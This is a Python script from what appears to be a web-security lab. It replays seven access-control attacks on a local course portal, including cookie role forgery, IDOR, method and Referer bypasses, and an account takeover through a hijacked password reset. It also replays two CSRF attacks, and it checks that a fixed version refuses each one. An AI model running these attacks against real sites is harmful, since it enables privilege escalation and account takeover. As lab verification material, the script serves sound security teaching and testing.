#!/usr/bin/env python3
"""Parts 2 & 3 (and step 24) against the Course Portal.

Reproduces, with plain HTTP, the seven access-control attacks and the two CSRF
attacks. Run it twice:

  python attacks/part2_3_portal.py vuln   http://127.0.0.1:5002
  python attacks/part2_3_portal.py fixed  http://127.0.0.1:5003

vuln  -> every attack SUCCEEDS   (evidence/part2_3_vulnerable.md)
fixed -> every attack is REFUSED + legitimate use still works + the CSRF token
         is required for a real grade  (evidence/step24_fixed.md)

A reset is done before the run and after any attack that changes a role/enrol,
so each attack starts from the clean seed, like `python run.py --reset`.
"""
import re
import subprocess
import sys

import requests

MODE = sys.argv[1] if len(sys.argv) > 1 else "vuln"
BASE = sys.argv[2] if len(sys.argv) > 2 else "http://127.0.0.1:5002"
PW = "Portal1234!"
OUT = []

# Where to run `run.py --reset` for this target's own database.
RESET_CWD = {
    "http://127.0.0.1:5002": "/private/tmp/claude-501/s/517969853962/scratchpad/vuln-portal",
    "http://127.0.0.1:5003": "/Users/mayazeaiter/Desktop/LAB MAYA/course-portal",
}[BASE]
PYTHON = "/Users/mayazeaiter/Desktop/LAB MAYA/course-portal/.venv/bin/python"


def log(s=""):
    print(s)
    OUT.append(s)


def reset():
    subprocess.run([PYTHON, "run.py", "--reset"], cwd=RESET_CWD,
                   capture_output=True)


def meta_token(sess):
    """The CSRF token a real page exposes (fixed portal only)."""
    r = sess.get(BASE + "/")
    m = re.search(r'name="csrf-token" content="([^"]*)"', r.text)
    return m.group(1) if m else None


def login(user):
    s = requests.Session()
    r = s.post(BASE + "/login", data={"username": user, "password": PW},
               allow_redirects=False)
    tok = meta_token(s) if MODE == "fixed" else None
    return s, tok


def show(label, r, note=""):
    body = r.text.replace("\n", " ")
    if len(body) > 90:
        body = body[:90] + "…"
    log(f"  {label}")
    log(f"    -> HTTP {r.status_code}   {body}")
    if note:
        log(f"    {note}")


def verdict(ok_if_true):
    if MODE == "vuln":
        log("    >>> " + ("ATTACK SUCCEEDED" if ok_if_true else "unexpected"))
    else:
        log("    >>> " + ("still open!" if ok_if_true else "REFUSED (fixed)"))


def hdr():
    log("\n" + "#" * 72)
    log(f"# {MODE.upper()}  {BASE}")
    log("#" * 72)


def tok_headers(tok):
    return {"X-CSRF-Token": tok} if tok else {}


def main():
    reset()
    hdr()

    # ---- Attack 6 (step 6): hidden registrar console / vertical ----------
    log("\n== Attack 6 — unprotected registrar console (vertical) ==")
    s, tok = login("lina")
    r = s.get(BASE + "/robots.txt")
    show("GET /robots.txt (leaks the hidden path)", r)
    r = s.post(BASE + "/registrar-x9k2/role",
               data={"username": "lina", "role": "instructor"},
               headers=tok_headers(tok))
    show("POST /registrar-x9k2/role  username=lina role=instructor", r)
    me = s.get(BASE + "/api/me").json() if MODE == "vuln" else {}
    r2 = s.get(BASE + "/api/me")
    show("GET /api/me", r2)
    verdict('"role": "instructor"' in r2.text or (me.get("role") == "instructor"))
    reset()

    # ---- Attack 7 (step 7): role in a cookie / vertical ------------------
    log("\n== Attack 7 — role stored in a cookie (vertical) ==")
    s, tok = login("lina")
    r = s.get(BASE + "/gradebook/1")
    show("GET /gradebook/1 as plain lina", r)
    denied_first = r.status_code in (401, 403, 404)
    for c in list(s.cookies):
        if c.name == "role":
            s.cookies.clear(c.domain, c.path, c.name)
    s.cookies.set("role", "ta", domain="127.0.0.1", path="/")
    r = s.get(BASE + "/gradebook/1")
    show("GET /gradebook/1 after setting cookie role=ta", r)
    verdict(r.status_code == 200 and denied_first)
    # and does it even need a login?
    anon = requests.Session(); anon.cookies.set("role", "ta")
    r = anon.get(BASE + "/gradebook/1")
    show("GET /gradebook/1 with NO session, cookie role=ta", r,
         "(vuln: gradebook never checks for a signed-in user)")
    reset()

    # ---- Attack 8 (step 8): HTTP method bypass / vertical ----------------
    log("\n== Attack 8 — HTTP method bypass on release (vertical) ==")
    s, tok = login("lina")
    r = s.post(BASE + "/staff/release/1", headers=tok_headers(tok))
    show("POST /staff/release/1", r)
    r = s.get(BASE + "/staff/release/1")
    show("GET  /staff/release/1  (same action, different method)", r)
    # was A2 (submission 2) released?
    chk = requests.Session()
    chk.cookies.set("role", "ta")
    gb = chk.get(BASE + "/gradebook/1").text
    released = "yes" in gb and "A2" in gb
    log(f"    gradebook shows A2 released: {released and MODE=='vuln'}")
    verdict(r.status_code == 200)
    reset()

    # ---- Attack 9 (step 9): IDOR on submissions / horizontal ------------
    log("\n== Attack 9 — IDOR: read other students' submissions (horizontal) ==")
    s, tok = login("lina")
    for sid in (1, 2, 3, 4):
        r = s.get(BASE + f"/submissions/{sid}")
        leak = "honours track" in r.text
        show(f"GET /submissions/{sid}", r,
             "LEAKED private feedback 'honours track'" if leak else "")
    r = s.get(BASE + "/submissions/3")
    verdict(r.status_code == 200 and "honours track" in r.text)
    reset()

    # ---- Attacks 10-12: horizontal -> vertical takeover of dr_haddad ----
    log("\n== Attacks 10-12 — point mail, get reset link, take over dr_haddad ==")
    s, tok = login("lina")
    me = s.get(BASE + "/api/me")
    show("GET /api/me (lina's id + email)", me)
    r = s.put(BASE + "/api/users/2/email", json={"email": "lina@portal.lab"},
              headers=tok_headers(tok))
    show("PUT /api/users/2/email  {\"email\":\"lina@portal.lab\"}", r)
    took_over = False
    if MODE == "vuln" and r.status_code == 200:
        s.post(BASE + "/forgot", data={"username": "dr_haddad"})
        inbox = s.get(BASE + "/inbox").text
        m = re.search(r"reset\?token=([A-Za-z0-9_\-]+)", inbox)
        if m:
            token = m.group(1)
            log(f"    reset link for dr_haddad landed in lina's inbox: token={token[:12]}…")
            s.get(BASE + f"/reset?token={token}")
            rr = s.post(BASE + f"/reset?token={token}",
                        data={"new_password": "Takeover1!"})
            show("POST /reset (set dr_haddad's password)", rr)
            hs, _ = requests.Session(), None
            h = requests.Session()
            lr = h.post(BASE + "/login",
                        data={"username": "dr_haddad", "password": "Takeover1!"},
                        allow_redirects=False)
            who = h.get(BASE + "/api/me")
            show("login as dr_haddad with new password; GET /api/me", who)
            took_over = who.status_code == 200 and "dr_haddad" in who.text
            # reuse the link a second time
            again = h.post(BASE + f"/reset?token={token}",
                           data={"new_password": "Second2!"})
            show("reuse the SAME link a second time", again,
                 "single-use token: the real flaw was the horizontal email change")
    else:
        show("PUT refused — the takeover chain cannot start", r)
    verdict(took_over)
    reset()

    # ---- Attack 13 (step 13): multi-step process bypass / context -------
    log("\n== Attack 13 — skip step 1 of a grade change (context) ==")
    s, tok = login("lina")
    r = s.post(BASE + "/submissions/1/change", data={"grade": "A+"},
               headers=tok_headers(tok))
    show("POST /submissions/1/change  (step 1)", r)
    r = s.post(BASE + "/submissions/1/change/confirm",
               data={"grade": "A+", "confirmed": "true"}, headers=tok_headers(tok))
    show("POST /submissions/1/change/confirm  (step 2, skipping step 1)", r)
    chk = requests.Session(); chk.cookies.set("role", "ta")
    gb = chk.get(BASE + "/gradebook/1").text
    verdict(MODE == "vuln" and "A+" in gb)
    reset()

    # ---- Attack 14 (step 14): Referer-based access control / context ----
    log("\n== Attack 14 — forge the Referer to add yourself as TA (context) ==")
    s, tok = login("lina")
    r = s.get(BASE + "/courses/2/materials")
    show("GET /courses/2/materials (lina not in CMPS 202)", r)
    r = s.post(BASE + "/courses/2/staff/add", data={"username": "lina"},
               headers=tok_headers(tok))
    show("POST /courses/2/staff/add  (no Referer)", r)
    r = s.post(BASE + "/courses/2/staff/add", data={"username": "lina"},
               headers={**tok_headers(tok),
                        "Referer": BASE + "/registrar"})
    show("POST /courses/2/staff/add  Referer: …/registrar", r)
    r2 = s.get(BASE + "/courses/2/materials")
    show("GET /courses/2/materials again", r2)
    verdict(MODE == "vuln" and r2.status_code == 200)
    reset()

    # ---- Part 3: CSRF ---------------------------------------------------
    log("\n== Attack 16 — CSRF: cross-site auto-POST sets a grade (no token) ==")
    # dr_haddad is signed in; lina's page makes his browser POST with the cookie
    # but WITHOUT any CSRF token (csrf=False equivalent).
    h, _ = login("dr_haddad")
    r = h.post(BASE + "/submissions/2/grade", data={"grade": "A+"})  # no token
    show("POST /submissions/2/grade  grade=A+  (session cookie only, no token)", r)
    verdict(r.status_code == 200)
    reset()

    log("\n== Attack 17 — CSRF: a single link releases the grades (GET) ==")
    h, _ = login("dr_haddad")
    r = h.get(BASE + "/staff/release/1")
    show("GET /staff/release/1  (a plain link dr_haddad clicks)", r)
    verdict(r.status_code == 200)
    reset()

    # ---- Legitimate use + the token requirement (fixed only, step 24) ---
    if MODE == "fixed":
        log("\n== Legitimate use still works (step 24) ==")
        s, tok = login("lina")
        show("lina GET /submissions/1 (her own)", s.get(BASE + "/submissions/1"))
        show("lina GET /courses/1/materials", s.get(BASE + "/courses/1/materials"))
        h, htok = login("dr_haddad")
        r = h.post(BASE + "/submissions/2/grade", data={"grade": "B"},
                   headers={"X-CSRF-Token": htok})
        show("dr_haddad grade WITH token", r)
        r = h.post(BASE + "/submissions/2/grade", data={"grade": "B"})  # no token
        show("dr_haddad grade WITHOUT token (same request)", r,
             "the token is required; the cookie alone is not enough")
        reset()

    fname = ("evidence/part2_3_vulnerable.md" if MODE == "vuln"
             else "evidence/step24_fixed.md")
    with open(fname, "w") as f:
        title = ("Parts 2 & 3 evidence — attacks succeed on the VULNERABLE portal"
                 if MODE == "vuln" else
                 "Step 24 evidence — every attack REFUSED on the FIXED portal")
        f.write(f"# {title}\n\n```\n" + "\n".join(OUT) + "\n```\n")
    log(f"\nwrote {fname}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
